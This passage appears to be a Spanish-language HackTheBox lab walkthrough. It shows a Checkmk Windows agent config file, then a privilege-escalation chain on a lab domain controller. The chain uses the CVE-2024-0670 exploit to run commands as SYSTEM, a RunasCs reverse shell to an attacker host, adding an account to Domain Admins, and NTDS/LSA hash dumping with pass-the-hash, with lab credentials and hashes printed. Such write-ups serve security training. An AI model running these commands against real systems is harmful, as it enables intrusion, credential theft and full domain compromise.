# $CUSTOM_AGENT_PATH$    -> is ProgramData/checkmk/agent/
# $CUSTOM_LOCAL_PATH$    -> is ProgramData/checkmk/agent/local

# 1. use http://www.yamllint.com/ for example to validate your yamllint
# 2. Windows filenames contains backslash \, ergo you have to write either "c:\\windows" or 'c:\windows'

# To disable any feature you may use two methods
# 1. commenting out with '#' recommended to use with one line declarations
# 2. renaming. Recommended to disable big parts of YAML tree
#   Most useful is adding _ at the beginning of name
#
# example
#         _logging: # <----- this structure is fully ignored by agent
#         logging:  # <----- this structure is accepted by agent

# Overriding values from the bakery( or defauts )
# For example we want to change sections set in output

# 1. All sections are included:
# sections: []  # <--- this is accepted as FULL list of sections, agent sends all data. To save your keystrokes

# 2a. Two sections:
# sections: [check_mk, systemtime]  # <--- this is accepted as list of two sections

# 2b. One section:
# sections: [plugins]  # <--- this is accepted as list of one section

# 3. We want to return back(Use values combined from default and bakery if present)
# 3a.
# sections: ~   # <--- this line is skipped, this value is estimated as undefined

# 3a.
# _sections: [plugins]   # <--- this name, '_sections' is unknown and will be ignored too


global:
    # section may be fully disabled
    # enabled: yes

    # Restrict access to certain IP addresses
    # If ipv6 is enabled, all listed ipv4 adresses are also accepted as
    # source adresses in their ipv6-mapped form. I.e. if
    # 192.168.56.0/24 is listed, connections from ::ffff:c0a8:3800/120
    # are also possible
    _only_from: # 127.0.0.1 192.168.56.0/24 ::1

    # Change port where the agent is listening ( default 6556 )
    # port: 6556

    # Disable ipv6 support. By default, ipv4 is always supported
    # and ipv6 is enabled additionally if supported by the system.
    # ipv6: no

    # encryption
    # encrypted: no

    # password
    # passphrase: secret

    # Allowed file extensions. The agent launches the program(script) only
    # when its extension is on the list of allowed ones.
    # execute: [exe, bat, vbs, cmd, ps1] # Supported: vbs, ps1, py, pl, exe, cmd, bat

    # Run sync scripts in parallel (to each other). Default is "yes"
    # async: yes

    # Just output certain sections

    # Include all possible sections:
    # sections: []

    # Valid example, but section is renamed to _sections and wil be ignored
    _sections:
        - check_mk
        - mrpe
        - skype
        - spool
        - plugins
        - local
        - winperf
        - uptime
        - systemtime
        - df
        - mem
        - services
        - msexch
        - dotnet_clrmemory
        - wmi_webservices
        - wmi_cpuload
        - ps
        - fileinfo
        - logwatch
        - openhardwaremonitor
        - agent_plugins

    # Useful example
    # sections: ~   # <--- this line is skipped as undefined
    # sections: []  # <--- this is accepted as FULL list of sections, agent send data from all sections

    # To disable section you have enumerate disabled section explicitly
    # To disable ps and fileinfo:
    _disabled_sections: [ps, fileinfo]

    # To ignore disabled_sections, you can use ~:
    # _disabled_sections: ~

    # In this case disabled_sections will be ignored too
    # disabled_sections: []

    #realtime data description
    # to control section manually change name from _realtime to realtime.
    _realtime:
        enabled: yes
        # specifies how long (in seconds) realtime updates are sent to
        # the last monitoring system that requested an update.
        # this should be longer than the request frequency (usually
        # one minute).
        # Please note that any new request cancels previous realtime
        # update schedules, so no more than one update is sent per second,
        # no matter if this timeout is "too high" or how many monitoring
        # systems are querying the agent.
        timeout: 90

        port: 6559
        # enable/disable encryption of regular agent output (default: no)
        encrypted: no

        # passphrase for encrypted communication.
        passphrase: this is my password
        # which sections are realtime, those three are by default
        run:
            - mem
            - df
            - winperf_processor

    # In seconds. Windows may be slow during WMI, increase the value when you have problems
    # wmi_timeout: 5

    # cpuload_method: 'use_perf' # set use_wmi if you have serious problems with the section


    # --------------------------------------------------------------
    # Internal log of agent
    # Write a logfile for tackling down crashes of the agent
    _logging:
        # folder with log file, empty is default which means '$CUSTOM_AGENT_PATH$\log'
        location:
        # name of file log, default is check_mk.log
        file :
        # log in file also internal debug messages, recommended when we have problems
        # allowed no, yes and all. Default yes!
        debug: yes
        # you may send logging messages in realtime in windows debug sink, default is yes
        windbg: yes

        # you may disable your eventlog ability
        eventlog: yes

        max_file_count: 5  # log rotation files quantity,  allowed 1..1024
        max_file_size: 8000000 # allowed 200K..200MB

ps:
    # enabled: yes
    # use_wmi: yes
    # full_path: yes # This value has effect only when use_wmi is set

winperf:
    # enabled: yes

    # changes only section name winperf_******
    # prefix: winperf

    # no - nothing(default), yes output trace to the log/winperf.log
    #trace: no

    # yes - separate process for winnperf to prevent ahndle leaking, no - locally
    #fork: yes



    # default value,  increase for heavy loaded machine
    # timeout: 10

    # Select counters to extract. The following counters
    # are needed by checks shipped with check_mk.
    # Format:
    # - id:name
    # where id is OS counter and name is part of CHECK_MK Header
    counters:
        #- 638: tcp_conn
        #- Terminal Services: ts_sessions

_logfiles:
    enabled: no
    # We do not support logfiles monitoring in agent at the moment
    # Please, use plugin mk_logwatch

fileinfo:
    # enabled: yes
    # below are possible examples
    path:
        # - 'c:\a\a' # generates missing| string
        # - 'c:\Users\Public\*.log' # real string to process
        # - "this\\is\\not\\recommended\\" # double quoating uses escape sequences
        # - 'c:\Users\Public\**\Desktop.ini' works, 8 files to control
        # - 'c:\Windows\Resources\**\aero\aero*.*' works too, you will get two files in 'c:\Windows\Resources\Themes\aero\'
        # - 'c:\dev\shared_public\*.*' # typical test folder, provided during development
        # - ''  # empty strings will be ignored
        # - '--' # all string without "C:\" or "\\" at start will be ignored too for security reason

logwatch:
    # enabled: yes

    # sendall: no   # this is MANDATORY, yes is useful only for debugging
    # vista_api: no # this is RECOMMENDED
    # skip_duplicated: no # if yes the same messages will be replaced with text [the above messages repeated <n> times]
    # max_size: 500000 # default value
    # max_line_length: -1 # -1 to ignore, or any positive, max length of the line
    # max_entries: -1     # -1 to ignore, or any positive, max count of lines to receive
    # timeout: -1         # -1 to ignore, or any positive, in seconds

     # entries in the windows eventlog
    logfile:
        # - 'EventLogName': <crit|warn|all|off> + [context|nocontext]
        # - 'Application': crit context # example
        # - 'System': warn nocontext    # another example
        # - 'YourOwn': all nocontext    # yet another example
        # - '*': warn nocontext         # This is default params for not missing entries

plugins:
    # enabled: yes

    # max_wait: 60 # max timeout for every sync plugin. Agen will gather plugins data no more than max_wait time.
                 # this is useful to terminate badly written or hanging plugins


    # async_start: yes # start plugins asynchronous, this is default

    # folders are scanned left -> right, order is important
    # all files from folders are gathered and verified, duplicated files will be removed
    # folders: ['$CUSTOM_PLUGINS_PATH$', '$BUILTIN_PLUGINS_PATH$' ]       # ProgramData/checkmk/agent/plugins & Program Files x86/checkmk/service/plugins

    _execution:
        # *********************************************************************************************
        # PATTERNS:
        # patterns 1. Absolute path: 'c:\Windows\*.exe' or '$CUSTOM_PLUGINS_PATH$\win_license.bat'
        #          2. Only Filename: 'mk_*.exe' or win_license.bat
        #             IMPORTANT: if you use relative path, then Agent takes only filename
        #                        'win_license.bat' and 'include\win_license.bat' are the same
        #
        # PRIORITY:
        # Most important is top-most pattern:
        # Most important is check_mk.user.yml, next check_mk.bakery.yml amd least important is check_mk.yml
        #
        # DUPLICATED Plugins:
        # Plugins with Duplicated names will not be executed:
        # if you have '$CUSTOM_PLUGINS_PATH$\winstat_an.bat' and '$BUILTIN_PLUGINS_PATH$\winstat_an.bat'
        # to execute only first one will run ^^^^^^^^^^^^^^                              xxxxxxxxxxxxxx
        #
        # *********************************************************************************************
        # execution pattern for  windows-updates.vbs:
        # all parameters below are DEFAULT set for every entry
        #- pattern     : '$CUSTOM_PLUGINS_PATH$\mk_inventory.vbs'  # Plugin name or absolute path . * and ? are allowed
        #  run         : yes                 # execute this plugin if plugin found
        #  async       : yes                 # agent will not wait for async plugins. Normally you will get data later.
        #  timeout     : 120                 # after 120 seconds process will be killed.
        #  cache_age   : 3600                # only combined with async, upto 3600 seconds we may reuse plugin output
                                             # default value is 0. Minimum positive value is 120.
        #  retry_count : 3                   # failure on start plugin, before stopping, default 0 which means never stop attempts
        #  cmd_line    : ''                  # reserved for future use
        #
        #- pattern     : '$CUSTOM_PLUGINS_PATH$\mk_scansql.vbs'    # Plugin name or absolute path . * and ? are allowed
        #  user       : 'sql_user sql_secret' # user name(domain is allowed) and password separated with one space
        #  run         : yes                 # execute this plugin if plugin found
        #
        #- pattern     : '$CUSTOM_PLUGINS_PATH$\network_access.bat'   # Plugin requires access to the Network.
        #  group       : 'Users'             # run plugin from the Internal Agent User belonging the this group
        #  run         : yes
        #
        #- pattern     : '$CUSTOM_PLUGINS_PATH$\win_license.bat'   # Plugin name. * and ? are allowed
        #  run         : No                  # do not run plugin even if found



        - pattern     : '$CUSTOM_PLUGINS_PATH$\*.*'         # in the ProgramData folder. DO NOT REMOVE THIS ENTRY
          timeout     : 30                  # after 30 seconds process will be killed. 60 sec is default in check_mk.yml
          run         : yes                 # ALL FOUND files will be started. This is default value

        - pattern     : '$BUILTIN_PLUGINS_PATH$\*.*'         # in the ProgramFiles folder. DO NOT REMOVE THIS ENTRY
          timeout     : 30                  # after 30 seconds process will be killed. 60 sec is default in check_mk.yml
          run         : no                  # No run, i.e disabled.

        - pattern     : '*'                 # This is safety entry. Try not use plugins outside your predefined folder
          run         : no                  # No run, i.e. disabked.

# ProgramData/checkmk/agent/local folder
local:
    # enabled: yes

    # max_wait: 60 # max timeout for every sync plugin. Agen will gather plugins data no more than max_wait time.
                   # this is useful to terminate badly written or hanging plugins


    # async_start: true # start plugins asynchronous, this is normal mode.

    # patterns will be scanned up down,
    # configuration is assigned to the first found file matching the pattern
    _execution:
        - pattern     : 'test_me.bat'   # Plugin name. * and ? are allowed
          #async: no                    # default is no
          timeout     : 35              # after 35 seconds process will be killed, default is 60 in check_mk.yml
          run         : yes             # execute this plugin.

        - pattern     : '*.*'           # in the user folder. DO NOT REMOVE THIS ENTRY
          run         : yes             # Do not run any files matching this pattern


mrpe:
    # enabled: yes

    # 60 is default, this is safe value, because mrpe checks are relative fast ergo
    # hitting this timeout is virtually not possible
    # timeout: 60

    # entries and cfg are the same as in the Legacy agent
    config:
        # *Relative* path are supported for checks and includes
        # Path below is equal to '$CUSTOM_AGENT_PATH$\plugins\your_check.com'
        # - check = Console 'plugins\your_check.com' CON CP /STATUS
        # - check = Console 'c:\windows\system32\mode.com' CON CP /STATUS
        # Special case with cache time and add or not cache time info to the output
        #       Description (max_age:add_info) command line
        # - check = Checker (100:yes) 'c:\windows\system32\mode.com'
        # - include user_name = $CUSTOM_AGENT_PATH$\mrpe_checks.cfg
        # - include = $CUSTOM_AGENT_PATH$\mrpe_checks.cfg


modules:
    enabled: yes

    #python: auto                          # allowed auto or system, system prevents module usage to execute *.py files

    #quick_reinstall: yes                  # use %temp% as temporary storage for modules when Windows agent is updated


system:
    enabled: yes

    #controller:
    #    run: yes        # start controller if controller presented
    #    check: yes                          # if yes that only the controller process connections could access agent monitoring data
                                             # set no if monitoring is lost and in log you find 'Connection forbidden: address'
    #    force_legacy: no                    # if yes always created for version with controller
    #    agent_channel: "localhost:28250"    # for controller
    #    local_only: no                      # bind to 127.0.0.1 or 0.0.0.0
    #    on_crash: "ignore"                  # possible values "ignore" or "emergency_mode". This is safety switch.
                                             # Use "emergency_mode" if controller crashes/disappear

    #firewall:
    #    mode: configure # allowed none, remove, configure
    #    port: auto # allowed all or auto

    #cleanup_uninstall: smart # allowed none, smart and all

    # wait_network: 30
    #
    #service:
    #    restart_on_crash: yes  # service will restart if crashed, you may set no to disable restarting
    #                           # no may be used if you have serious problems with crasghing and starting
    #    error_mode: log        # ignore or log
    #    start_mode: auto       # Possible values are: auto - service starts with boot, demand - requires manual starting
    #                           # disabled - service cannot be started manually and should be enabled
```

Ahora revisamos los permisos en las siguientes rutas.
```powershell
PS C:\ProgramData\checkmk\agent> icacls 'C:\ProgramData\checkmk\agent\plugins'
C:\ProgramData\checkmk\agent\plugins BUILTIN\Users:(I)(OI)(CI)(RX)
                                     NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
                                     BUILTIN\Administrators:(I)(OI)(CI)(F)
                                     CREATOR OWNER:(I)(OI)(CI)(IO)(F)

Successfully processed 1 files; Failed processing 0 files
PS C:\ProgramData\checkmk\agent> icacls 'C:\ProgramData\checkmk\agent\local'
C:\ProgramData\checkmk\agent\local BUILTIN\Users:(I)(OI)(CI)(RX)
                                   NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
                                   BUILTIN\Administrators:(I)(OI)(CI)(F)
                                   CREATOR OWNER:(I)(OI)(CI)(IO)(F)

Successfully processed 1 files; Failed processing 0 files
```

`BUILTIN\Users` tiene solo lectura y ejecución (RX) en ambas carpetas; no puede dejar ahí un plugin. `CREATOR OWNER` solo aplica a objetos que alguien ya pudo crear, así que no da permiso para crear archivos.

A continuación revisaremos si existe algún CVE para realizar la elevación de privilegios.

Existe el `CVE-2024-0670`: escalada local en el agente Windows, corregida en 2.2.0p23 y 2.1.0p40; también afectaba 2.0.0. Depende de la versión instalada. Vamos a intentar explotarla para ver podemos elevar privilegios.

El `CVE-2024-0670` funciona mediante archivos temporales: el agente de Checkmk crea un `.cmd` en `C:\Windows\Temp` y lo ejecuta. Si ya existe allí un archivo protegido contra escritura con el nombre que espera, el agente puede fallar al reemplazarlo y aun así ejecutarlo con sus privilegios. El aviso de Checkmk menciona nombres como `cmk_all_<PID>_1.cmd`; la PoC original describe una variación del contador.

Pero antes de explotar, vamos a revisar si podemos escribir en `Temp` y si hay un archivo `MSI` del agente.
```powershell
PS C:\ProgramData\checkmk\agent> icacls C:\Windows\Temp
C:\Windows\Temp: Access is denied.
Successfully processed 0 files; Failed processing 1 files
PS C:\ProgramData\checkmk\agent> Get-ChildItem C:\Windows\Installer -Filter *.msi -ErrorAction SilentlyContinue


    Directory: C:\Windows\Installer


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         3/28/2025   3:08 PM       12637696 1e6f2.msi
-a----         5/10/2023   9:16 AM         184320 387c2.msi
-a----         5/10/2023   9:21 AM         184320 387c6.msi
-a----         5/10/2023   9:35 AM         192512 387ca.msi
-a----         5/10/2023   9:39 AM         192512 387ce.msi
-a----          4/2/2025   6:24 PM       60895232 387d1.msi


PS C:\ProgramData\checkmk\agent> Get-ChildItem C:\Windows\Temp -Filter 'cmk_*_*.cmd' -ErrorAction SilentlyContinue
PS C:\ProgramData\checkmk\agent>

PS C:\ProgramData\checkmk\agent> $p="$env:WINDIR\Temp\cmk_probe_$PID.tmp"; try { [IO.File]::WriteAllText($p,"probe"); "Puede escribir en Temp"; Remove-Item $p -Force } catch { "No puede escribir en Temp: $($_.Exception.Message)" }
Puede escribir en Temp
```

A continuación, consultamos el nombre y la versión del MSI 1e6f2.msi en modo de solo lectura:
```powershell
PS C:\ProgramData\checkmk\agent> $i=New-Object -ComObject WindowsInstaller.Installer; $d=$i.OpenDatabase('C:\Windows\Installer\1e6f2.msi',0); foreach($k in 'ProductName','ProductVersion'){$v=$d.OpenView("SELECT ``Value`` FROM ``Property`` WHERE ``Property``='$k'");$v.Execute();$r=$v.Fetch();"$k=$($r.StringData(1))"}
ProductName=Check MK Agent 2.1
ProductVersion=2.1.0.50010
```

Con esto confirmamos que aplica. A continuación, procedemos a explotarlo con el siguiente exploit: https://github.com/magicrc/CVE-2024-0670.
```powershell
PS C:\temp> .\CVE-2024-0670.ps1 -MinPID 1000 -MaxPID 10000 -Cmd "whoami > C:\temp\cmk-proof.txt"
[!] Read access to C:\Windows\Temp is denied.
```

Tras fallar el exploit, podemos tratar de explotarlo desde la cuenta de `web_svc`. Para ello, usaremos `RunasCs.exe` para pivotar de user.
```powershell
PS C:\temp> .\RunasCs.exe web_svc 'dksehdgh712!@#' cmd.exe -r 10.10.14.73:9001 -l 2

[+] Running in session 0 with process function CreateProcessWithLogonW()
[+] Using Station\Desktop: Service-0x0-5b3802f$\Default
[+] Async process 'C:\Windows\system32\cmd.exe' with pid 4100 created in background.
```

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  rlwrap nc -lvnp 9001
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::9001
Ncat: Listening on 0.0.0.0:9001
Ncat: Connection from 10.129.243.199.
Ncat: Connection from 10.129.243.199:65248.
Microsoft Windows [Version 10.0.20348.3207]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nanocorp\web_svc
```

Ahora reintentamos.
```powershell
C:\Windows\system32>powershell
powershell
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\Windows\system32> cd C:\temp
cd C:\temp

PS C:\temp> .\CVE-2024-0670.ps1 -MinPID 1000 -MaxPID 10000 -Cmd "whoami > C:\temp\cmk-proof.txt"
.\CVE-2024-0670.ps1 -MinPID 1000 -MaxPID 10000 -Cmd "whoami > C:\temp\cmk-proof.txt"
[+] Searching for Check MK installer...
[+] Found: C:\Windows\Installer\1e6f2.msi
[+] Using command: whoami > C:\temp\cmk-proof.txt
[+] Preparing 18000 .cmd files...
[*] Progress: 0%
[*] Progress: 10%
[*] Progress: 20%
[*] Progress: 30%
[*] Progress: 40%
[*] Progress: 50%
[*] Progress: 60%
[*] Progress: 70%
[*] Progress: 80%
[*] Progress: 90%
[*] Progress: 100%
[+] Triggering MSI to execute command...
[+] Done

PS C:\temp> type C:\temp\cmk-proof.txt
type C:\temp\cmk-proof.txt
nt authority\system
```

Vemos que ha funcionado, ahora hemos verificado que ejecuta comandos como administrador por detrás. Lo siguiente es añadir el usuario `web_svc` como `domain admin`, para traernos todos los hashes NTLM del dominio.
```powershell
PS C:\temp> .\CVE-2024-0670.ps1 -MinPID 1000 -MaxPID 10000 -Cmd 'net group "Domain Admins" web_svc /add /domain'
.\CVE-2024-0670.ps1 -MinPID 1000 -MaxPID 10000 -Cmd 'net group "Domain Admins" web_svc /add /domain'
[+] Searching for Check MK installer...
[+] Found: C:\Windows\Installer\1e6f2.msi
[+] Using command: net group "Domain Admins" web_svc /add /domain
[+] Preparing 18000 .cmd files...
[*] Progress: 0%
[*] Progress: 10%
[*] Progress: 20%
[*] Progress: 30%
[*] Progress: 40%
[*] Progress: 50%
[*] Progress: 60%
[*] Progress: 70%
[*] Progress: 80%
[*] Progress: 90%
[*] Progress: 100%
[+] Triggering MSI to execute command...
[+] Done

PS C:\temp> net group "Domain Admins" /domain
Group name     Domain Admins
Comment        Designated administrators of the domain

Members

-------------------------------------------------------------------------------
Administrator            web_svc
The command completed successfully.
```

Finalmente dumpeamos todo.
```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  nxc smb DC01.nanocorp.htb -u 'web_svc' -p 'dksehdgh712!@#' --ntds --lsa
SMB         10.129.243.199  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:nanocorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.243.199  445    DC01             [+] nanocorp.htb\web_svc:dksehdgh712!@# (admin)
SMB         10.129.243.199  445    DC01             [*] Dumping LSA secrets
SMB         10.129.243.199  445    DC01             NANOCORP\DC01$:aes256-cts-hmac-sha1-96:0dce328f60ceb5e16bb8f65251bf9e4eb6922b21d8b069ecd375305670e26e2d
SMB         10.129.243.199  445    DC01             NANOCORP\DC01$:aes128-cts-hmac-sha1-96:2e811f6efd5572886fe4a206321f1d69
SMB         10.129.243.199  445    DC01             NANOCORP\DC01$:des-cbc-md5:d949834cd667314f
SMB         10.129.243.199  445    DC01             NANOCORP\DC01$:plain_password_hex:0baa3bfb065795dd8172c8e53082dc8b8c31bd4e91dd2304df1751326799d168818ef76dae5e61acd7d235285490b12428d1974e199bf44884c1197eed356ac33ea29c005b4ab76438f45bc8a5a6360b3c33387cf1edeb3fea66510230d6d54acef9980a288d619d97cedabba511170f419497ff63052e3a20ca9818cdd02dc2fdddc6809a7d81cc8674015db0f85800ca3c9d4bbad6cd2ab65bdfbe2bb9cfe4f302126ee2641d829a0000f3225369c4b5c853b79dda4646b7caedcaf370334669a3f5296f508a6f065a8cc25c81bd3ab677864f3c8efa1c5d305b93b2b665479dbbd100616e7d38303bd673bc446484
SMB         10.129.243.199  445    DC01             NANOCORP\DC01$:aad3b435b51404eeaad3b435b51404ee:209ce1eeeaa473fa30ea5518170d1470:::
SMB         10.129.243.199  445    DC01             dpapi_machinekey:0x5131e8069eabcec174d8da9d60155d5168fa8f94
dpapi_userkey:0xdd83455b9cc48628460318b0daaddc36aaa50333
SMB         10.129.243.199  445    DC01             [+] Dumped 6 LSA secrets to /root/.nxc/logs/lsa/DC01_10.129.243.199_2026-11-29_122613.secrets and /root/.nxc/logs/lsa/DC01_10.129.243.199_2026-11-29_122613.cached
SMB         10.129.243.199  445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.129.243.199  445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:541f4c0063c05d503fd4acb87c046358:::
SMB         10.129.243.199  445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         10.129.243.199  445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:40a21f29fd0f5c9374ded20cb0dc9554:::
SMB         10.129.243.199  445    DC01             nanocorp.htb\web_svc:1103:aad3b435b51404eeaad3b435b51404ee:8c8c66765e18bd3d6720dc34ce969b85:::
SMB         10.129.243.199  445    DC01             nanocorp.htb\monitoring_svc:3101:aad3b435b51404eeaad3b435b51404ee:3f40355b5414ef3fe57f3cb589deeb50:::
SMB         10.129.243.199  445    DC01             DC01$:1000:aad3b435b51404eeaad3b435b51404ee:209ce1eeeaa473fa30ea5518170d1470:::
SMB         10.129.243.199  445    DC01             [+] Dumped 6 NTDS hashes to /root/.nxc/logs/ntds/DC01_10.129.243.199_2026-11-29_122613.ntds of which 5 were added to the database
SMB         10.129.243.199  445    DC01             [*] To extract only enabled accounts from the output file, run the following command:
SMB         10.129.243.199  445    DC01             [*] cat /root/.nxc/logs/ntds/DC01_10.129.243.199_2026-11-29_122613.ntds | grep -iv disabled | cut -d ':' -f1
SMB         10.129.243.199  445    DC01             [*] grep -iv disabled /root/.nxc/logs/ntds/DC01_10.129.243.199_2026-11-29_122613.ntds | cut -d ':' -f1
```

```sh
╭─ root [at] exegol-htb 🎭 [on]  /home/htb/labs/NanoCorp
╰─ >>  nxc smb DC01.nanocorp.htb -u 'administrator' -H '541f4c0063c05d503fd4acb87c046358' --exec-method smbexec -X 'whoami'
SMB         10.129.243.199  445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:nanocorp.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.243.199  445    DC01             [+] nanocorp.htb\administrator:541f4c0063c05d503fd4acb87c046358 (admin)
SMB         10.129.243.199  445    DC01             [+] Executed command via smbexec
SMB         10.129.243.199  445    DC01             nt authority\system
```
